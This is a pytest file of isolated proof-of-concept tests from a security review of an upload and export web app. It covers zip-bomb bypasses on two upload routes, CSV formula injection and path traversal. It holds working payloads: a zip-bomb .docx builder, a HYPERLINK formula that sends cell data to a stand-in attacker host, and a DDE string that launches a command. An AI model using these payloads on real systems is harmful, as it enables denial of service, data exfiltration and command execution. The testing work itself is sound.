"""Safe local PoCs for the injection / file-handling static review (2026-11-10).

Isolated: temp SQLite DB, temp UPLOAD_DIR, httpx ASGITransport, every background
job stubbed out. No network, no real DB, no live server, nothing written in the repo.

Run from the repo root:
    .venv/bin/python3 -m pytest <this file> -q -p no:cacheprovider
"""
import asyncio
import csv
import functools
import io
import json
import os
import sqlite3
import time
import uuid
import zipfile
from pathlib import Path

import httpx
import pytest

import app as app_module
import core.database as _database
import core.settings as _settings
from app import app
from core.auth import create_access_token, hash_password
from core.database import create_project, create_user_with_role, init_db

REPO = Path(app_module.__file__).resolve().parent


# ── fixtures (same pattern as tests/test_api_authz_matrix.py) ─────────────────

@pytest.fixture()
def env(monkeypatch, tmp_path):
    monkeypatch.setattr(_database, "DB_PATH", tmp_path / "poc.db")
    monkeypatch.setitem(_settings.settings.database_backend_map, "identity", "sqlite")
    up = tmp_path / "uploads"
    up.mkdir()
    monkeypatch.setattr(app_module, "UPLOAD_DIR", up)
    from core.cost_tracker import cost_tracker
    monkeypatch.setattr(app_module, "_PER_USER_RPM", 100000)
    monkeypatch.setattr(app_module, "_user_request_times", {})
    monkeypatch.setattr(cost_tracker, "pre_flight", lambda *a, **k: None)
    asyncio.run(init_db())
    return tmp_path


def _client():
    return httpx.AsyncClient(transport=httpx.ASGITransport(app=app, raise_app_exceptions=False),
                             base_url="http://test")


async def _user(role="analyst"):
    email = f"{role}-{uuid.uuid4().hex[:8]}@test.local"
    u = await create_user_with_role(email, email.split("@")[0], hash_password("[REDACTED]"), role)
    return u, {"Authorization": f"Bearer {create_access_token(u['id'], u['email'])}"}


@functools.lru_cache(maxsize=1)
def _bomb_docx() -> bytes:
    """~0.5 MB .docx whose word/document.xml declares 520 MiB (all zeros).
    Built by streaming; never decompressed by this test."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        info = zipfile.ZipInfo("word/document.xml")
        info.compress_type = zipfile.ZIP_DEFLATED
        chunk = b"\0" * (1 << 20)
        with z.open(info, "w", force_zip64=True) as w:
            for _ in range(520):
                w.write(chunk)
    return buf.getvalue()


# ── F1: zip-bomb guard is applied on some upload paths but not others ─────────

def test_f1_guard_itself_rejects_the_payload():
    from core.security_utils import UnsafeUploadError, check_zip_bomb
    data = _bomb_docx()
    assert len(data) < 2 * 1024 * 1024          # small on the wire
    with pytest.raises(UnsafeUploadError):
        check_zip_bomb(data)                     # guard recognises it as a bomb


def test_f1_upload_route_rejects_but_copilot_and_batch_routes_accept(env, monkeypatch):
    calls = {}
    monkeypatch.setattr(app_module, "_ingest_client_doc_bg",
                        lambda path, *a, **k: calls.setdefault("copilot", path))
    monkeypatch.setattr(app_module, "run_batch_job",
                        lambda batch_id, entries, params: calls.setdefault("batch", entries))
    bomb = _bomb_docx()

    async def go():
        u, h = await _user("analyst")
        p = await create_project(u["id"], "PoC", "PoC client", ["Payables"])
        async with _client() as c:
            # control: /upload goes through _write_temp_file -> check_zip_bomb -> 422
            r_upload = await c.post("/upload", headers=h,
                                    files={"file": ("req.docx", bomb, "application/octet-stream")},
                                    data={"api_key": "[REDACTED]", "provider": "anthropic"})
            # /api/copilot/projects/{id}/upload: no check_zip_bomb, file stored and queued for parsing
            r_copilot = await c.post(f"/api/copilot/projects/{p['id']}/upload", headers=h,
                                     files={"file": ("fdd.docx", bomb, "application/octet-stream")})
            # /batch/upload: outer ZIP is fine, the inner .docx bomb is never checked
            outer = io.BytesIO()
            with zipfile.ZipFile(outer, "w", zipfile.ZIP_STORED) as z:
                z.writestr("inner.docx", bomb)
            r_batch = await c.post("/batch/upload", headers=h,
                                   files={"file": ("batch.zip", outer.getvalue(), "application/zip")},
                                   data={"api_key": "[REDACTED]", "provider": "anthropic"})
        return r_upload, r_copilot, r_batch

    r_upload, r_copilot, r_batch = asyncio.run(go())
    assert r_upload.status_code == 422 and "unsafe" in r_upload.text.lower()
    # PoC assertions: the same payload is accepted and handed to a parser on two other routes
    assert r_copilot.status_code == 200, r_copilot.text
    assert r_copilot.json()["status"] == "queued"
    assert Path(calls["copilot"]).read_bytes() == bomb
    assert r_batch.status_code == 202, r_batch.text
    (name, path), = calls["batch"]
    assert name == "inner.docx" and Path(path).read_bytes() == bomb


# ── F2: CSV formula injection in the KG module test-case export ───────────────

def test_f2_kg_module_csv_export_emits_live_formula(env, monkeypatch):
    import core.knowledge_base as kbmod
    monkeypatch.setattr(kbmod.KnowledgeBase, "iter_entries", lambda self, *a, **k: iter([]))
    module = f"PocModule{uuid.uuid4().hex[:6]}"
    payload = '=HYPERLINK("http://attacker.invalid/?d="&A2,"Open details")'

    async def go():
        u, h = await _user("super_admin")
        con = sqlite3.connect(str(_database.DB_PATH))
        now = time.time()
        con.execute("INSERT INTO kg_entities (id,type,name,props_json,project_id,created_at) VALUES (?,?,?,?,?,?)",
                    ("m1", "module", module, "{}", "", now))
        con.execute("INSERT INTO kg_entities (id,type,name,props_json,project_id,created_at) VALUES (?,?,?,?,?,?)",
                    ("t1", "test_case", payload, json.dumps({"test_data": "-2+3+cmd|' /C calc'!A0"}), "1", now))
        con.execute("INSERT INTO kg_edges (from_id,to_id,relation,weight,created_at) VALUES (?,?,?,?,?)",
                    ("t1", "m1", "BELONGS_TO", 1.0, now))
        con.commit(); con.close()
        async with _client() as c:
            r_csv = await c.get(f"/api/knowledge-graph/modules/{module}/test-cases/download?fmt=csv", headers=h)
            r_xlsx = await c.get(f"/api/knowledge-graph/modules/{module}/test-cases/download?fmt=xlsx", headers=h)
        return r_csv, r_xlsx

    r_csv, r_xlsx = asyncio.run(go())
    assert r_csv.status_code == 200, r_csv.text
    rows = list(csv.DictReader(io.StringIO(r_csv.text)))
    # PoC assertion: the cell reaches the CSV verbatim, starting with '=' (live formula in Excel)
    assert rows[0]["Test Case"] == payload and rows[0]["Test Case"].startswith("=")
    assert rows[0]["Test Data"].startswith("-2+3+cmd|")
    # contrast: the .xlsx branch of the same route is hardened (string, not formula)
    import openpyxl
    wb = openpyxl.load_workbook(io.BytesIO(r_xlsx.content))
    cells = [c for ws in wb.worksheets for row in ws.iter_rows() for c in row
             if "HYPERLINK" in str(c.value or "")]
    assert cells and all(c.data_type != "f" for c in cells)


def test_f2b_neutralize_text_misses_dde_payload_starting_with_a_digit():
    from core.excel_safety import neutralize_text
    from core.security_utils import csv_safe
    p = "-2+3+cmd|' /C calc'!A0"
    assert neutralize_text(p) == p            # left as-is (bypass)
    assert csv_safe(p).startswith("'")        # the other helper does neutralise it


# ── F3: release code reaches a filesystem path unvalidated ───────────────────

def _case_insensitive_fs(tmp_path) -> bool:
    probe = tmp_path / "CaseProbe"
    probe.write_text("x")
    return (tmp_path / "caseprobe").exists()


def test_f3_release_engine_reads_json_outside_release_features(tmp_path):
    if not _case_insensitive_fs(tmp_path):
        pytest.skip("filesystem is case-sensitive: .upper() limits traversal to upper-case paths")
    from core.oracle_intelligence.release_engine import OracleReleaseIntelligence
    leak = tmp_path / "leak.json"
    leak.write_text(json.dumps({"Payables": [{"feature_id": "X1", "name": "n",
                                              "description": "SENTINEL-OUTSIDE-DATA-DIR"}]}))
    base = REPO / "data" / "release_features"
    rel = os.path.relpath(str(tmp_path / "leak"), start=str(base))
    assert rel.startswith("..")
    data = OracleReleaseIntelligence._load_structural_features(None, rel)
    # PoC assertion: a file outside data/release_features was opened and parsed
    assert data["Payables"][0]["description"] == "SENTINEL-OUTSIDE-DATA-DIR"
